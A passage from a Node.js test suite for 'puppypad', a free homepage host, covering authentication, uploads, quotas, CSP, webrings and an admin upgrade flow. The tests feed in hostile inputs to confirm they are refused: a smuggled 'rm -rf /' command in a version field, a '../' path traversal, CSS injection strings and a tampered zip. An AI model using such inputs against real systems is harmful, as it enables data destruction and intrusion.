  assert.equal(db.prepare('SELECT COUNT(*) n FROM reports').get().n, before);
});

test('report submissions are rate limited per connection', async () => {
  await member('reportlimited');
  const send = () => request(app).post('/report').set('Host', 'pad.test').set('X-Forwarded-For', '10.9.9.9').type('form').send({ site: 'reportlimited', details: 'again' });
  for (let i = 0; i < 5; i++) assert.equal((await send()).status, 200);
  assert.equal((await send()).status, 429);
});

test('password reset: the emailed link sets a new password once, and logs out other sessions', async () => {
  const m = await member('forgetful');
  await req('post', '/forgot').type('form').send({ email: 'forgetful@example.com' });
  const token = lastLink('reset');
  assert.equal((await req('post', '/reset').type('form').send({ token, password: 'short' })).status, 400); // too short: token not spent
  const done = await req('post', '/reset').type('form').send({ token, password: 'brandnewpassword' });
  assert.equal(done.status, 302);
  assert.equal(done.headers.location, '/dashboard');
  assert.equal((await req('get', '/dashboard').set('Cookie', m.cookie)).status, 302); // the old session is gone
  assert.equal((await req('post', '/reset').type('form').send({ token, password: 'anotherpassword' })).status, 400); // single use
  assert.equal((await req('post', '/login').type('form').send({ username: 'forgetful', password: 'longpassword1' })).status, 401);
  assert.equal((await req('post', '/login').type('form').send({ username: 'forgetful', password: 'brandnewpassword' })).status, 302);
  const unknown = await req('post', '/forgot').type('form').send({ email: 'nobody@example.com' }); // same answer, so it can't probe for accounts
  assert.match(unknown.text, /If that address has a site here/);
});

test('logging out ends the session on the server, not just in the browser', async () => {
  const m = await member('leaver');
  const before = db.prepare("SELECT COUNT(*) n FROM sessions s JOIN users u ON u.id = s.user_id WHERE u.username = 'leaver'").get().n;
  const out = await req('post', '/logout').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf });
  assert.equal(out.status, 302);
  assert.equal(db.prepare("SELECT COUNT(*) n FROM sessions s JOIN users u ON u.id = s.user_id WHERE u.username = 'leaver'").get().n, before - 1);
  assert.equal((await req('get', '/dashboard').set('Cookie', m.cookie)).status, 302); // a copied cookie no longer works
});

test('deleting a file removes it, tidies emptied folders, and stays inside the site', async () => {
  const m = await member('tidy');
  const site = path.join(process.env.DATA_DIR, 'sites', 'tidy');
  await req('post', '/dashboard/save').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, path: 'a/b/page.html', content: 'x' });
  assert.ok(fs.existsSync(path.join(site, 'a/b/page.html')));
  const del = await req('post', '/dashboard/delete').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, path: 'a/b/page.html' });
  assert.equal(del.status, 302);
  assert.equal(fs.existsSync(path.join(site, 'a')), false); // both emptied folders went with it
  assert.equal((await req('get', '/a/b/page.html', 'tidy.pad.test')).status, 404);
  await member('neighbour');
  await req('post', '/dashboard/delete').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, path: '../neighbour/index.html' });
  assert.ok(fs.existsSync(path.join(process.env.DATA_DIR, 'sites', 'neighbour', 'index.html')));
  assert.ok(fs.existsSync(path.join(site, 'index.html')));
});

test("a member's own not_found.html is their 404 page", async () => {
  const m = await member('custom404');
  assert.doesNotMatch((await req('get', '/nope', 'custom404.pad.test')).text, /lost puppy/);
  await req('post', '/dashboard/save').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, path: 'not_found.html', content: '<h1>lost puppy</h1>' });
  const res = await req('get', '/nope', 'custom404.pad.test');
  assert.equal(res.status, 404);
  assert.equal(res.text, '<h1>lost puppy</h1>');
});

test('the main site sends a Content-Security-Policy; member sites and the editor do not', async () => {
  const m = await member('cspdog');
  const home = await req('get', '/');
  assert.match(home.headers['content-security-policy'], /script-src 'self' 'nonce-[\w+/=]+'/);
  assert.match(home.headers['content-security-policy'], /frame-ancestors 'none'/);
  const dash = await req('get', '/dashboard').set('Cookie', m.cookie);
  const nonce = dash.headers['content-security-policy'].match(/'nonce-([\w+/=]+)'/)[1];
  assert.ok(dash.text.includes(`<script nonce="${nonce}">`)); // the uploader runs
  assert.notEqual(nonce, (await req('get', '/dashboard').set('Cookie', m.cookie)).headers['content-security-policy'].match(/'nonce-([\w+/=]+)'/)[1]);
  assert.equal((await req('get', '/', 'cspdog.pad.test')).headers['content-security-policy'], undefined); // members may run their own scripts
  for (const p of ['/dashboard/edit', '/dashboard/edit/', '/Dashboard/Edit']) { // every spelling the router accepts
    const ed = await req('get', `${p}?path=index.html`).set('Cookie', m.cookie);
    assert.equal(ed.status, 200, p);
    assert.equal(ed.headers['content-security-policy'], undefined, p);
  }
});

test('uploads and imports go through temp files on disk and leave none behind', async () => {
  const m = await member('tempdog');
  const tmp = path.join(process.env.DATA_DIR, 'tmp');
  const site = path.join(process.env.DATA_DIR, 'sites', 'tempdog');
  assert.equal((await upload(m, 'pic.gif', 'GIF89a-one')).status, 200);
  assert.equal(fs.readFileSync(path.join(site, 'pic.gif'), 'utf8'), 'GIF89a-one');
  await upload(m, 'bad.exe', 'MZ'); // refused type: its temp file still goes
  await upload(m, 'big.txt', 'x'.repeat(1048577)); // over MAX_FILE_MB: multer stops mid-file
  await importZip(m, await makeZip([['a.html', 'zipped a'], ['b/c.css', 'p{}'], ['huge.txt', 'x'.repeat(1048577)]]));
  assert.equal(fs.readFileSync(path.join(site, 'a.html'), 'utf8'), 'zipped a');
  assert.equal(fs.readFileSync(path.join(site, 'b/c.css'), 'utf8'), 'p{}');
  await importZip(m, Buffer.from('not a zip'));
  assert.deepEqual(fs.readdirSync(tmp), []);
});

test('an uploaded page is still checked for phishing', async () => {
  const m = await member('phishup');
  await upload(m, 'login.html', '<title>PayPal login</title><input type="password">');
  assert.ok(db.prepare("SELECT 1 FROM reports WHERE site = 'phishup' AND reason = 'Auto-flag'").get());
});

test('a zip that fails partway through unpacking leaves the site and the temp folder untouched', async () => {
  const m = await member('halfzip');
  const site = path.join(process.env.DATA_DIR, 'sites', 'halfzip');
  const zip = await makeZip([['first.html', 'fine'], ['second.html', 'x'.repeat(5000)]]);
  // claim the second entry inflates to 10 bytes: yauzl aborts mid-stream once more than that comes out
  const cd = zip.lastIndexOf(Buffer.from([0x50, 0x4b, 0x01, 0x02]));
  zip.writeUInt32LE(10, cd + 24);
  const res = await importZip(m, zip);
  assert.match(res.text, /could not be read/);
  assert.equal(fs.existsSync(path.join(site, 'first.html')), false); // the entry unpacked before the failure never moved in
  assert.deepEqual(fs.readdirSync(path.join(process.env.DATA_DIR, 'tmp')), []);
});

test('uploads are turned away while the disk is too full to hold them', async () => {
  const m = await member('fulldisk');
  const real = fs.statfsSync;
  fs.statfsSync = (p) => ({ ...real(p), bavail: 10, blocks: 1000, bsize: 4096 }); // 1% free
  try {
    const res = await upload(m, 'a.txt', 'x');
    assert.equal(res.status, 503);
    const json = await req('post', '/dashboard/upload').set('Cookie', m.cookie).set('Accept', 'application/json')
      .field('_csrf', m.csrf).field('dir', '').attach('files', Buffer.from('x'), 'b.txt');
    assert.equal(json.status, 503);
    assert.match(json.body.error, /short on space/);
  } finally { fs.statfsSync = real; }
  assert.equal((await upload(m, 'a.txt', 'x')).status, 200); // and accepted again once there is room
});

test('the space-used line stays right through uploads, edits, replacements and deletes without rewalking the folder', async () => {
  const m = await member('tally');
  const dir = path.join(process.env.DATA_DIR, 'sites', 'tally');
  const shown = async () => (await req('get', '/dashboard').set('Cookie', m.cookie)).text.match(/Space used<\/div><div class="v">(.*?) <small>of .*? in (\d+) file/).slice(1).join(' / ');
  const realWalk = U.dirSize;
  let walks = 0;
  U.dirSize = (...a) => { walks++; return realWalk(...a); };
  const truth = () => { const s = realWalk(dir); return `${U.fmtBytes(s.total)} / ${s.count}`; };
  await shown(); // fills the cache
  walks = 0;
  await upload(m, 'a.txt', 'x'.repeat(3000));
  assert.equal(await shown(), truth());
  await upload(m, 'a.txt', 'x'.repeat(10)); // replacing shrinks it
  assert.equal(await shown(), truth());
  await req('post', '/dashboard/save').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, path: 'b.html', content: 'y'.repeat(5000) });
  assert.equal(await shown(), truth());
  assert.equal(walks, 0); // all of that without walking the folder again
  await req('post', '/dashboard/delete').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, path: 'b.html' });
  assert.equal(await shown(), truth());
  U.dirSize = realWalk;
});

test('disk totals come from the background refresh, not from walking folders on each request', async () => {
  const m = await member('outside');
  const shown = async () => (await req('get', '/dashboard').set('Cookie', m.cookie)).text.match(/in (\d+) file/)[1];
  const before = await shown();
  fs.writeFileSync(path.join(process.env.DATA_DIR, 'sites', 'outside', 'restored.txt'), 'x'); // a restore, behind the app's back
  const realWalk = U.dirSize;
  let walks = 0;
  U.dirSize = (...a) => { walks++; return realWalk(...a); };
  try {
    assert.equal(await shown(), before);
    assert.equal(walks, 0);
    await app.refreshUsage();
    assert.equal(await shown(), String(Number(before) + 1));
    assert.equal(walks, 0); // the refresh walks off the main thread, not with the blocking walker

    // an upload that lands while the refresh is walking is not undone by the walk's older totals
    const realAsync = U.dirSizeAsync;
    let release;
    // only this site's walk is held, until the upload has landed
    U.dirSizeAsync = async (dir) => { const stale = await realAsync(dir); if (dir.endsWith('outside')) await new Promise((r) => { release = r; }); return stale; };
    try {
      const refreshing = app.refreshUsage();
      while (!release) await new Promise(setImmediate);
      await upload(m, 'during.txt', 'x');
      release();
      await refreshing;
    } finally { U.dirSizeAsync = realAsync; }
    assert.equal(await shown(), String(Number(before) + 2));

    // a move while the refresh walks may be counted twice or missed, so that walk's totals are dropped too
    release = null;
    U.dirSizeAsync = async (dir) => { if (dir.endsWith('outside')) await new Promise((r) => { release = r; }); return dir.endsWith('outside') ? { total: 0, count: 0 } : realAsync(dir); };
    try {
      const refreshing = app.refreshUsage();
      while (!release) await new Promise(setImmediate);
      await req('post', '/dashboard/move').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, from: 'during.txt', to: 'moved.txt' });
      release();
      await refreshing;
    } finally { U.dirSizeAsync = realAsync; }
    assert.equal(await shown(), String(Number(before) + 2));
  } finally { U.dirSize = realWalk; }
});

test('the style editor writes puppypad.css, reads it back, keeps hand-written CSS and links it into the front page once asked', async () => {
  const m = await member('stylish');
  const root = path.join(process.env.DATA_DIR, 'sites', 'stylish');
  const css = path.join(root, 'puppypad.css');
  const page = async (q = '') => (await req('get', `/dashboard/style${q}`).set('Cookie', m.cookie)).text;
  const save = (s) => req('post', '/dashboard/style').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, ...s });
  const style = require('../src/style');
  const night = { ...style.PRESETS.night };
  delete night.name;

  let text = await page();
  assert.match(text, /<option selected>Comic Sans<\/option>/); // the sky preset until something is saved
  assert.doesNotMatch(text, /Add it to index.html/);
  assert.match(await page('?preset=night'), /value="#14141f"/);

  assert.equal((await save(night)).status, 302);
  assert.deepEqual(style.parse(fs.readFileSync(css, 'utf8')), night);
  text = await page();
  assert.match(text, /<option selected>solid<\/option>/);
  assert.match(text, /Add it to index.html/);

  // hand-written CSS below the block survives a save
  fs.appendFileSync(css, '\nh1 { color: hotpink; }\n');
  app.forgetUsage('stylish');
  await save({ ...night, font: 'Georgia' });
  assert.match(fs.readFileSync(css, 'utf8'), /--font: Georgia.*\n[^]*h1 \{ color: hotpink; \}/);
  assert.equal(fs.readFileSync(css, 'utf8').match(/puppypad-style:/g).length, 2); // one block: its opening and closing comments

  // anything not on the form's lists is refused, and nothing is written
  const before = fs.readFileSync(css, 'utf8');
  for (const bad of [{ font: 'x;}</style>' }, { page: 'red' }, { width: '99999' }, { cursor: 'url(evil)' }]) {
    assert.match(decodeURIComponent((await save({ ...night, ...bad })).headers.location), /err=Pick each setting/);
  }
  assert.equal(fs.readFileSync(css, 'utf8'), before);

  await req('post', '/dashboard/style/link').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf });
  const index = fs.readFileSync(path.join(root, 'index.html'), 'utf8');
  assert.match(index, /<\/style>\n<link rel="stylesheet" href="\/puppypad.css">/);
  await req('post', '/dashboard/style/link').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf });
  assert.equal(fs.readFileSync(path.join(root, 'index.html'), 'utf8'), index); // only once
  assert.doesNotMatch(await page(), /Add it to index.html/);
});

test('a puppypad.css written by hand is kept whole below the new block', () => {
  const style = require('../src/style');
  const s = style.clean(style.PRESETS.pastel);
  const out = style.merge('body { margin: 0; }\n', s);
  assert.ok(out.startsWith('/* puppypad-style: '));
  assert.ok(out.endsWith('*/\nbody { margin: 0; }\n'));
  assert.deepEqual(style.parse(out), s);
  assert.equal(style.merge(out, s), out); // saving the same settings again changes nothing
  assert.equal(style.parse('/* puppypad-style: {"page":"red"} */'), null);
  assert.equal(style.tail(`${out}h1 { color: red; }`), '\nbody { margin: 0; }\nh1 { color: red; }'); // the preview puts it after the new block, as the saved file does
  // only a real, active <link> counts, and the new one goes after every style block
  assert.equal(style.hasLink('<a href="/puppypad.css">css</a><!-- <link rel="stylesheet" href="/puppypad.css"> -->'), false);
  assert.equal(style.hasLink('<link rel="stylesheet" href="puppypad.css">'), true);
  assert.equal(style.hasLink('<link rel="preload" href="/puppypad.css" as="style">'), false);
  assert.equal(style.hasLink('<link rel="stylesheet" href="/puppypad.css.bak">'), false);
  assert.equal(style.tail('body { margin: 0; }'), '\nbody { margin: 0; }'); // a file with no block previews whole, as it is saved
  assert.equal(style.clean({ ...s, page: [s.page] }), null); // a repeated field is refused, not thrown on
  assert.equal(style.link('<head><style>a{}</style><style>b{}</style></head>'), '<head><style>a{}</style><style>b{}</style><link rel="stylesheet" href="/puppypad.css">\n</head>');
});

test('a new page starts from the member\'s starter layout, linked to puppypad.css', async () => {
  await req('post', '/signup').type('form').send({ username: 'scribe', email: 'scribe@example.com', password: 'longpassword1', agree: '1', starter: 'notebook' });
  const res = await req('get', `/verify?token=${lastLink('verify')}`);
  const cookie = res.headers['set-cookie'][0].split(';')[0];
  const csrf = (await req('get', '/dashboard').set('Cookie', cookie)).text.match(/name="_csrf" value="([^"]+)"/)[1];
  const fresh = async (p) => (await req('get', `/dashboard/edit?path=${p}`).set('Cookie', cookie)).text;
  let text = await fresh('about.html');
  assert.match(text, /--desk/); // the notebook layout
  assert.match(text, /&lt;\/style&gt;\n&lt;link rel=&quot;stylesheet&quot; href=&quot;\/puppypad.css&quot;&gt;/);
  assert.doesNotMatch(await fresh('notes.txt'), /--desk/); // only pages get a layout
  await req('post', '/dashboard/starter').set('Cookie', cookie).type('form').send({ _csrf: csrf, starter: 'arcade', confirm: '1' });
  text = await fresh('more.html');
  assert.match(text, /--tile-min/); // follows the starter picked since
  assert.doesNotMatch(await fresh('index.html'), /puppypad\.css/); // an existing page opens as it is
});

test('password hashing does not block: hashes are made and checked asynchronously', async () => {
  let yielded = false;
  setImmediate(() => { yielded = true; });
  const hash = await U.hashPw('longpassword1');
  assert.ok(yielded, 'other work ran while the hash was computed'); // scryptSync wrapped in an async function would not let it
  yielded = false;
  setImmediate(() => { yielded = true; });
  await U.checkPw('longpassword1', hash);
  assert.ok(yielded);
  assert.equal(await U.checkPw('longpassword1', hash), true);
  assert.equal(await U.checkPw('wrongpassword', hash), false);
  assert.equal(await U.checkPw('anything', 'not-a-hash'), false);
});

test('a reset link that does not work is refused before any hashing', async () => {
  const real = U.hashPw;
  let hashed = 0;
  U.hashPw = (...a) => { hashed++; return real(...a); };
  try {
    const res = await req('post', '/reset').type('form').send({ token: 'made-up', password: 'longpassword1' });
    assert.equal(res.status, 400);
    assert.equal(hashed, 0);
  } finally { U.hashPw = real; }
});

test('an error thrown inside an async handler is a 500, not a crashed process', async () => {
  const realCheck = U.checkPw;
  U.checkPw = () => { throw new Error('boom'); }; // /login is async; under Express 4 this rejection took the process down
  const realError = console.error;
  console.error = () => {};
  try {
    await signup('throwdog', 'throwdog@example.com');
    const res = await req('post', '/login').type('form').send({ username: 'throwdog', password: 'longpassword1' });
    assert.equal(res.status, 500);
    assert.match(res.text, /Something broke/);
  } finally {
    U.checkPw = realCheck;
    console.error = realError;
  }
  assert.equal((await req('get', '/healthz')).status, 200); // still serving
});

test('a POST that is not a form gets the normal answer, not a crash', async () => {
  const res = await req('post', '/login').set('Content-Type', 'application/json').send('{"username":"x"}');
  assert.equal(res.status, 401);
});

test('webring next and prev go the right way, with or without a trailing slash', async () => {
  const a = await member('ringa');
  const b = await member('ringb');
  for (const [m, n] of [[a, 'ringa'], [b, 'ringb']]) {
    await req('post', '/dashboard/save').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, path: 'x.html', content: 'x' });
    await req('post', '/dashboard/webring').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, webring: '1' });
    makeListed(n);
  }
  for (const slash of ['', '/']) {
    assert.match((await req('get', `/webring/next${slash}?from=ringa`)).headers.location, /ringb\./);
    assert.match((await req('get', `/webring/prev${slash}?from=ringb`)).headers.location, /ringa\./);
  }
});

test('release tags compare as numbers', () => {
  const { newer } = require('../src/upgrade');
  assert.ok(newer('v0.10.0', 'v0.9.9'));
  assert.ok(newer('v1.0.0', 'v0.99.99'));
  assert.ok(!newer('v0.2.0', 'v0.2.0'));
  assert.ok(!newer('v0.2.0', 'v0.3.0'));
});

test('admin upgrade button only asks the host watcher for the release it showed', async () => {
  const login = await req('post', '/login').type('form').send({ username: 'boss@example.com', password: 'longpassword1' });
  const cookie = login.headers['set-cookie'][0].split(';')[0];
  const page = () => req('get', '/admin').set('Cookie', cookie);
  const csrf = (await page()).text.match(/name="_csrf" value="([^"]+)"/)[1];
  // answers redirect back to /admin, so a reload never re-sends the form; this returns the message they carry
  const post = async (body) => decodeURIComponent((await req('post', '/admin/upgrade').set('Cookie', cookie).type('form').send({ _csrf: csrf, ...body })).headers.location);
  const dir = path.join(process.env.DATA_DIR, 'upgrade');
  const request = path.join(dir, 'request');

  assert.match((await page()).text, /upgrade watcher is not running/);
  assert.match(await post({ action: 'check' }), /^\/admin\?err=.*not running/);
  assert.ok(!fs.existsSync(request));

  const now = Math.floor(Date.now() / 1000);
  fs.writeFileSync(path.join(dir, 'state'), `status=idle\ncurrent=v0.9.0\nlatest=v0.10.0\nurl=https://github.com/DeRusto/puppypad/releases/tag/v0.10.0\npublished_at=${now}\nseen_at=${now}\n`);
  fs.writeFileSync(path.join(dir, 'notes'), 'Add <b>things</b>\n');
  const shown = (await page()).text;
  assert.match(shown, /Running <code>v0\.9\.0<\/code>/);
  assert.match(shown, /Add &lt;b&gt;things&lt;\/b&gt;/);
  assert.match(shown, /upgrade to v0\.10\.0/);

  assert.match(await post({ action: 'upgrade', target: 'v0.11.0' }), /no longer the newest/);
  assert.match(await post({ action: 'upgrade', target: 'v0.10.0; rm -rf /' }), /no longer the newest/);
  assert.ok(!fs.existsSync(request));
  assert.match(await post({ action: 'upgrade', target: 'v0.10.0' }), /^\/admin\?ok=Upgrade queued/);
  assert.equal(fs.readFileSync(request, 'utf8'), 'upgrade v0.10.0\n');
  const following = (await req('get', '/admin?ok=Upgrade%20queued').set('Cookie', cookie)).text;
  assert.match(following, /Upgrade queued/);
  assert.match(following, /refreshes itself[\s\S]*<script data-follow/);
  assert.match(await post({ action: 'check' }), /already under way/);
  assert.equal(db.prepare("SELECT detail FROM admin_log WHERE action = 'upgrade'").get().detail, 'v0.9.0 -> v0.10.0');

  const other = await member('upgrade-nosy');
  assert.equal((await req('post', '/admin/upgrade').set('Cookie', other.cookie).type('form').send({ _csrf: other.csrf, action: 'check' })).status, 404);
});

test('pages link the stylesheet by a URL that carries its hash, so it can be cached for a year', async () => {
  const href = (await req('get', '/')).text.match(/<link rel="stylesheet" href="(\/site\.css\?v=[0-9a-f]{12})">/)[1];
  const css = await req('get', href);
  assert.equal(css.status, 200);
  assert.match(css.headers['content-type'], /text\/css/);
  assert.match(css.headers['cache-control'], /max-age=31536000, immutable/);
  assert.match(css.text, /--pee:#ffe14d/);
});

test('SEO: robots, sitemap, favicon, and page meta', async () => {
  const robots = await req('get', '/robots.txt');
  assert.equal(robots.status, 200);
  assert.match(robots.headers['content-type'], /text\/plain/);
  assert.match(robots.text, /Disallow: \/dashboard/);
  assert.match(robots.text, /Sitemap: http:\/\/pad\.test\/sitemap\.xml/);
  // public noindex pages stay crawlable, or crawlers never see the tag
  for (const pub of ['/login', '/signup', '/forgot', '/reset', '/feed']) assert.ok(!robots.text.includes(`Disallow: ${pub}`), pub);

  // a listed site (old enough, has an update) appears in the sitemap; a fresh one does not
  const old = Date.now() - 48 * 3600000;
  db.prepare("INSERT INTO users (username, email, pw_hash, verified, created_at, updated_at, updates) VALUES ('oldtimer', 'oldtimer@example.com', 'x', 1, ?, ?, 1)").run(old, old);
  // verified and updated, but too new to be listed (NEW_SITE_HOURS), so it must stay out of the sitemap
  const fresh = Date.now();
  db.prepare("INSERT INTO users (username, email, pw_hash, verified, created_at, updated_at, updates) VALUES ('newpuppy', 'newpuppy@example.com', 'x', 1, ?, ?, 1)").run(fresh, fresh);
  const sitemap = await req('get', '/sitemap.xml');
  assert.equal(sitemap.status, 200);
  assert.match(sitemap.text, /<loc>http:\/\/pad\.test\/<\/loc>/);
  assert.match(sitemap.text, /<loc>http:\/\/pad\.test\/site\/oldtimer<\/loc><lastmod>/);
  assert.ok(!sitemap.text.includes('/site/newpuppy'));
  assert.ok(!sitemap.text.includes('/dashboard'));

  // browse canonicals are self-referential: a sorted/paged listing is not a copy of page one
  assert.match((await req('get', '/browse')).text, /<link rel="canonical" href="http:\/\/pad\.test\/browse">/);
  assert.match((await req('get', '/browse?sort=hits')).text, /<link rel="canonical" href="http:\/\/pad\.test\/browse\?sort=hits&amp;page=1">/);

  assert.equal((await req('get', '/favicon.ico')).status, 200);
  assert.equal((await req('get', '/og.svg')).status, 200);
  assert.equal((await req('get', '/og.png')).status, 200);

  const home = await req('get', '/');
  assert.match(home.text, /<meta name="description" content="[^"]*free homepage host/);
  assert.match(home.text, /<link rel="canonical" href="http:\/\/pad\.test\/">/);
  assert.match(home.text, /property="og:title"/);
  assert.match(home.text, /property="og:image" content="http:\/\/pad\.test\/og\.png"/);
  assert.match(home.text, /application\/ld\+json/);
  assert.ok(!home.text.includes('noindex'));

  const dash = await req('get', '/login');
  assert.match(dash.text, /<meta name="robots" content="noindex">/);

  const profile = await req('get', '/site/oldtimer');
  assert.match(profile.text, /<link rel="canonical" href="http:\/\/pad\.test\/site\/oldtimer">/);
});

test('the webring holds only sites that joined it', async () => {
  const a = await member('ringer');
  await member('loner');
  makeListed('ringer', 'loner');
  assert.match((await req('get', '/dashboard/widgets').set('Cookie', a.cookie)).text, /Join the webring/);
  await req('post', '/dashboard/webring').set('Cookie', a.cookie).type('form').send({ _csrf: a.csrf, webring: '1' });
  assert.match((await req('get', '/dashboard/widgets').set('Cookie', a.cookie)).text, /Leave the webring/);
  for (let i = 0; i < 10; i++) {
    const to = (await req('get', '/webring/random')).headers.location;
    assert.notEqual(to, '/'); // lands on a joined site
    assert.doesNotMatch(to, /loner/);
  }
  assert.match((await req('get', '/webring/prev?from=loner')).headers.location, /ringer\./); // loner is not in the ring, so its neighbour is
  await req('post', '/dashboard/webring').set('Cookie', a.cookie).type('form').send({ _csrf: a.csrf, webring: '0' });
  assert.equal((await req('get', '/webring/random')).headers.location.includes('ringer'), false);
});

test('a hidden site stays off listings, feeds and the ring, and asks not to be indexed', async () => {
  const a = await member('shyone');
  const f = await member('fanone');
  makeListed('shyone');
  await req('post', '/dashboard/webring').set('Cookie', a.cookie).type('form').send({ _csrf: a.csrf, webring: '1' });
  await req('post', '/follow').set('Cookie', f.cookie).type('form').send({ _csrf: f.csrf, site: 'shyone' });
  await req('post', '/dashboard/save').set('Cookie', a.cookie).type('form').send({ _csrf: a.csrf, path: 'index.html', content: 'hi' });
  assert.match((await req('get', '/browse')).text, /shyone/);
  assert.match((await req('get', '/feed').set('Cookie', f.cookie)).text, /shyone/);
  await req('post', '/dashboard/hidden').set('Cookie', a.cookie).type('form').send({ _csrf: a.csrf, hidden: '1' });
  assert.match((await req('get', '/dashboard').set('Cookie', a.cookie)).text, /Show my site again/);
  assert.doesNotMatch((await req('get', '/browse')).text, /shyone/);
  assert.doesNotMatch((await req('get', '/sitemap.xml')).text, /shyone/);
  assert.doesNotMatch((await req('get', '/feed').set('Cookie', f.cookie)).text, /shyone/);
  for (let i = 0; i < 5; i++) assert.doesNotMatch((await req('get', '/webring/random')).headers.location, /shyone/);
  const page = await req('get', '/', 'shyone.pad.test');
  assert.equal(page.status, 200);
  assert.equal(page.headers['x-robots-tag'], 'noindex');
  const profile = await req('get', '/site/shyone');
  assert.equal(profile.status, 200);
  assert.equal(profile.headers['x-robots-tag'], 'noindex');
  await req('post', '/dashboard/hidden').set('Cookie', a.cookie).type('form').send({ _csrf: a.csrf, hidden: '0' });
  assert.match((await req('get', '/browse')).text, /shyone/);
  assert.equal((await req('get', '/', 'shyone.pad.test')).headers['x-robots-tag'], undefined);
});

test('a new site asks not to be indexed until it is listed', async () => {
  const a = await member('freshpad');
  await req('post', '/dashboard/save').set('Cookie', a.cookie).type('form').send({ _csrf: a.csrf, path: 'index.html', content: 'hi' });
  assert.equal((await req('get', '/', 'freshpad.pad.test')).headers['x-robots-tag'], 'noindex');
  assert.equal((await req('get', '/site/freshpad')).headers['x-robots-tag'], 'noindex');
  makeListed('freshpad');
  assert.equal((await req('get', '/', 'freshpad.pad.test')).headers['x-robots-tag'], undefined);
  assert.equal((await req('get', '/site/freshpad')).headers['x-robots-tag'], undefined);
});

test('unhide notices say back in the listings only when the Site is listed', async () => {
  const boss = await cardBoss();
  const fresh = await member('notyet');
  const toggle = async (hidden) => decodeURIComponent((await req('post', '/dashboard/hidden').set('Cookie', fresh.cookie).type('form').send({ _csrf: fresh.csrf, hidden })).headers.location);
  assert.match(await toggle('1'), /Your site is hidden from browsing\./);
  assert.match(await toggle('0'), /Your site is no longer hidden by you\. It joins the listings once it has an edit/);
  assert.doesNotMatch(await toggle('1'), /back in the listings/);
  assert.match(await toggle('0'), /no longer hidden by you/);
  assert.match((await post(boss, '/admin/hide', { site: 'notyet', action: 'hide', reason: 'gray-area game embed' })).text, /notyet is hidden from browsing/);
  assert.match(await toggle('1'), /Your site is hidden from browsing\./);
  const both = (await req('get', '/admin?q=notyet').set('Cookie', boss.cookie)).text.split('<tr>').find((r) => r.includes('>notyet</a>'));
  assert.match(both, /admin-hidden/);
  assert.match(both, /hidden by member/);
  assert.match((await post(boss, '/admin/hide', { site: 'notyet', action: 'unhide' })).text, /notyet is no longer hidden by a moderator, but the member still has it hidden/);
  assert.match(await toggle('0'), /Your site is back in the listings\.|no longer hidden by you/);
  assert.match((await post(boss, '/admin/hide', { site: 'notyet', action: 'hide', reason: 'gray-area game embed' })).text, /notyet is hidden from browsing/);
  const lifted = (await post(boss, '/admin/hide', { site: 'notyet', action: 'unhide' })).text;
  assert.match(lifted, /notyet is no longer hidden by a moderator\./);
  assert.doesNotMatch(lifted, /back in the listings/);
  assert.doesNotMatch((await req('get', '/browse')).text, /notyet/);
});

test('bandwidth guard: daily cap per site, hotlinked media throttled, usage on dashboard and admin', async () => {
  const m = await member('bigpad');
  await upload(m, 'index.html', '<p>hi</p>');
  await upload(m, 'dog.png', 'png');
  const host = 'bigpad.pad.test';
  const bw = () => db.prepare("SELECT bw_day, bw_bytes FROM users WHERE username = 'bigpad'").get();
  assert.equal((await req('get', '/', host)).status, 200);
  assert.equal(bw().bw_bytes, 9);
  assert.equal(bw().bw_day, new Date().toISOString().slice(0, 10));
  assert.match((await req('get', '/dashboard').set('Cookie', m.cookie)).text, /Bandwidth today<\/div><div class="v">9 B <small>of 1024 MB/);
  const login = await req('post', '/login').type('form').send({ username: 'boss@example.com', password: 'longpassword1' });
  const admin = (await req('get', '/admin?q=bigpad').set('Cookie', login.headers['set-cookie'][0].split(';')[0])).text;
  assert.match(admin, /bigpad<\/a> <small><a href="\/admin\?site=bigpad&amp;q=bigpad#act">act<\/a><\/small><br>/);
  assert.match(admin, /<br><small>9 B<\/small><\/td><\/tr>/);

  // over the cap: files rest until midnight UTC; yesterday's bytes do not count
  db.prepare("UPDATE users SET bw_bytes = ? WHERE username = 'bigpad'").run(1024 * 1048576);
  const res = await req('get', '/', host);
  assert.equal(res.status, 429);
  assert.ok(Number(res.headers['retry-after']) <= 86400);
  db.prepare("UPDATE users SET bw_day = '2000-01-01' WHERE username = 'bigpad'").run();
  assert.equal((await req('get', '/', host)).status, 200);

  // media embedded by another domain is throttled; member sites and pages are not
  const get = (file, referer) => req('get', file, host).set('Referer', referer);
  for (let i = 0; i < 60; i++) assert.equal((await get('/dog.png', 'https://elsewhere.example/page')).status, 200);
  assert.equal((await get('/dog.png', 'https://elsewhere.example/page')).status, 429);
  assert.equal((await get('/dog.pn%67', 'https://elsewhere.example/page')).status, 429); // encoded name is the same file
  assert.equal((await get('/dog.png', 'http://friend.pad.test/')).status, 200);
  assert.equal((await get('/', 'https://elsewhere.example/page')).status, 200);
  assert.equal((await req('get', '/dog.png', host)).status, 200);
});

test('a member keeps a larger quota after QUOTA_MB is lowered', async () => {
  const m = await member('roomy');
  assert.equal(db.prepare("SELECT quota_mb FROM users WHERE username = 'roomy'").get().quota_mb, 1); // signup records the current quota
  db.prepare("UPDATE users SET quota_mb = 2 WHERE username = 'roomy'").run(); // as if QUOTA_MB was 2 before it dropped to 1
  await upload(m, 'a.txt', 'x'.repeat(600 * 1024));
  assert.doesNotMatch((await upload(m, 'b.txt', 'x'.repeat(600 * 1024))).text, /over your/);
  assert.match((await upload(m, 'c.txt', 'x'.repeat(900 * 1024))).text, /over your 2 MB limit/);
  assert.match((await req('get', '/dashboard').set('Cookie', m.cookie)).text, /of 2 MB/);
  // a zip import unpacks up to the member's own quota, not the lower default
  db.prepare("UPDATE users SET quota_mb = 3 WHERE username = 'roomy'").run();
  const res = await importZip(m, await makeZip([['d.txt', 'x'.repeat(600 * 1024)], ['e.txt', 'x'.repeat(600 * 1024)]]));
